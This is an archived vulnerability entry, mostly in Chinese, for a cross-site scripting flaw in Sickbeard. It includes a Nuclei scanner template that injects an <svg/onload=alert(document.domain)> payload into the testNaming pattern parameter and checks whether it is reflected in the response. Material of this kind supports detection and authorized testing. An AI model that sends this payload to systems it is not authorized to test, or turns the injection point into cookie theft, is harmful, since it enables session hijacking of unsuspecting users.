---
title: 'sick-beard-xss: Sickbeard - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Sickbeard
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sick-beard-xss.yaml
biupoc_url: https://poc.biu.life/ti/UvnxMx-byG6GADf9tJ3rxfSu4AhJgGR2x-phYKLukSJPu94nRDSjsKYZyEL9fuG3DavjcHjKQmFJx_vGu7ea6VsD8A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sick-beard-xss.yaml
- https://github.com/sobinge/nuclei-templates/blob/main/http/vulnerabilities/other/sick-beard-xss.yaml
- https://x.com/akashc99/status/related-to-sick-beard-xss
- https://github.com/projectdiscovery/nuclei/issues/299
- https://www.exploit-db.com/exploits/48712
- https://artemis-scanner.readthedocs.io/en/latest/user-guide/configuration.html
---

# sick-beard-xss: Sickbeard - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UvnxMx-byG6GADf9tJ3rxfSu4AhJgGR2x-phYKLukSJPu94nRDSjsKYZyEL9fuG3DavjcHjKQmFJx_vGu7ea6VsD8A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sickbeard
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sickbeard contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: sick-beard-xss

info:
  name: Sickbeard - Cross-Site Scripting
  author: pikpikcu
  severity: high
  description: Sickbeard contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://sickbeard.com/
    - https://github.com/midgetspy/Sick-Beard
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
    shodan-query: sickbeard
  tags: xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/config/postProcessing/testNaming?pattern=%3Csvg/onload=alert(document.domain)%3E"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - <svg/onload=alert(document.domain)>
        part: body

      - type: word
        words:
          - "text/html"
        part: header
# digest: 4b0a004830460221008373f6e0ec31b12daa355f2b1c73d2a57d209875c704ed332722bb0d3b30e572022100ac6e631724a480bda596210a54078abd77ed5761c9f7c6dea61a64ebaaf53054:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sick-beard-xss-sickbeard-cross-site-scripting.yaml`](../../pocs/2025/2025_sick-beard-xss-sickbeard-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sick-beard-xss.yaml
- https://github.com/sobinge/nuclei-templates/blob/main/http/vulnerabilities/other/sick-beard-xss.yaml
- https://x.com/akashc99/status/related-to-sick-beard-xss
- https://github.com/projectdiscovery/nuclei/issues/299
- https://www.exploit-db.com/exploits/48712
- https://artemis-scanner.readthedocs.io/en/latest/user-guide/configuration.html
